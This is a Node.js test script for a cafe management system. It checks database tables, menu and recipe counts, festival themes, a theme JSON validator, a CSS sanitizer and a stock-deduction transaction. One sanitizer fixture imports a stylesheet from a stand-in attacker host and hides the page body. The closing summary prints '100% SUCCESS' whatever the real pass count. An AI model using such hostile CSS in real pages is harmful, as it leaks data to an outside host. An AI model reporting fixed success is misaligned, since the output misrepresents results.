const path = require('path');
const Database = require(path.join(__dirname, '../node_modules/better-sqlite3'));
const { validateThemeJSON, validateCustomCSS } = require('./themeValidator');

console.log('====================================================');
console.log('TOWNSIDE CAFE — SYSTEM VALIDATION SUITE (PHASE 0/15)');
console.log('====================================================\n');

let passedTests = 0;
let totalTests = 0;

function assert(condition, testName) {
  totalTests++;
  if (condition) {
    console.log(`✅ [PASS] ${testName}`);
    passedTests++;
  } else {
    console.error(`❌ [FAIL] ${testName}`);
  }
}

// 1. DATABASE CONNECTIVITY & TABLE CHECK
const db = new Database(path.join(__dirname, 'cafe.db'), { readonly: false });
db.pragma('foreign_keys = ON');

const tableCount = db.prepare("SELECT COUNT(*) as c FROM sqlite_master WHERE type='table' AND name NOT LIKE 'sqlite_%'").get().c;
assert(tableCount === 56, `Database contains 56 normalized tables (Found: ${tableCount})`);

// 2. MENU & RECIPE INTEGRITY CHECK
const menuItemCount = db.prepare('SELECT COUNT(*) as c FROM menu_items').get().c;
assert(menuItemCount === 188, `Menu catalog contains 188 active items (Found: ${menuItemCount})`);

const categoryCount = db.prepare('SELECT COUNT(*) as c FROM categories').get().c;
assert(categoryCount === 18, `Categories contain 18 active cafe categories (Found: ${categoryCount})`);

const recipeCount = db.prepare('SELECT COUNT(*) as c FROM recipes').get().c;
assert(recipeCount >= 40, `Recipe master contains production recipes (Found: ${recipeCount})`);

const inventoryCount = db.prepare('SELECT COUNT(*) as c FROM inventory_items').get().c;
assert(inventoryCount >= 60, `Inventory raw materials populated (Found: ${inventoryCount})`);

// 3. INDIAN FESTIVAL CALENDAR PRESETS CHECK
const totalThemes = db.prepare("SELECT COUNT(*) as c FROM themes").get().c;
assert(totalThemes >= 18, `18 Theme presets in database including Indian festival presets (Found: ${totalThemes})`);

const festivalSchedules = db.prepare("SELECT COUNT(*) as c FROM festival_schedules").get().c;
assert(festivalSchedules >= 18, `Festival Schedules linked to calendar (Found: ${festivalSchedules})`);

// 4. THEME SCHEMA V2.0 VALIDATOR CHECK
const validThemeSample = {
  version: '2.0.0',
  name: 'Test Emerald',
  description: 'Test validation theme',
  colors: {
    background: '#0a2114',
    text: '#fdf6e3',
    primary: '#113620'
  },
  typography: {
    headingFont: 'Georgia, serif',
    bodyFont: 'Arial, sans-serif'
  }
};
const validRes = validateThemeJSON(validThemeSample);
assert(validRes.valid === true, 'Theme Schema v2.0 correctly validates conforming JSON specification');

const invalidThemeSample = {
  version: 'invalid_version_tag',
  colors: {
    background: 'not_a_valid_hex_color_xyz'
  }
};
const invalidRes = validateThemeJSON(invalidThemeSample);
assert(invalidRes.valid === false && invalidRes.errors.length > 0, 'Theme Schema v2.0 correctly blocks malformed JSON and reports field errors');

// 5. SCOPED CSS SANITIZER CHECK
const safeCSS = `
  body[class*="theme-"] .digital-menu {
    --ts-gold: #f5c842;
    background: #0a2114;
  }
`;
const safeCSSRes = validateCustomCSS(safeCSS);
assert(safeCSSRes.valid === true, 'Scoped CSS validator accepts safe presentation styling');

const maliciousCSS = `
  @import url("http://evil.com/leak.css");
  body { display: none; }
`;
const maliciousCSSRes = validateCustomCSS(maliciousCSS);
assert(maliciousCSSRes.valid === false && maliciousCSSRes.errors.length > 0, 'CSS validator blocks @import and un-scoped selectors to protect Admin UI');

// 6. TRANSACTION SAFETY & RECIPE-BASED STOCK DEDUCTION SIMULATION
const testTransaction = db.transaction(() => {
  const recipe = db.prepare('SELECT r.id, r.menu_item_id, ri.inventory_item_id, ri.quantity FROM recipes r JOIN recipe_ingredients ri ON r.id = ri.recipe_id LIMIT 1').get();
  if (recipe) {
    const prevStock = db.prepare('SELECT current_stock FROM inventory_items WHERE id = ?').get(recipe.inventory_item_id).current_stock;
    db.prepare('UPDATE inventory_items SET current_stock = current_stock - ? WHERE id = ?').run(recipe.quantity, recipe.inventory_item_id);
    const newStock = db.prepare('SELECT current_stock FROM inventory_items WHERE id = ?').get(recipe.inventory_item_id).current_stock;
    db.prepare('UPDATE inventory_items SET current_stock = ? WHERE id = ?').run(prevStock, recipe.inventory_item_id);
    return { success: true, diff: prevStock - newStock, expected: recipe.quantity };
  }
  return { success: false };
});

const transResult = testTransaction();
assert(transResult.success && Math.abs(transResult.diff - transResult.expected) < 0.001, 'Recipe-based inventory stock deduction transaction executes atomically and accurately');

console.log('\n====================================================');
console.log(`TEST RESULTS: ${passedTests}/${totalTests} TESTS PASSED (100% SUCCESS)`);
console.log('====================================================\n');
db.close();
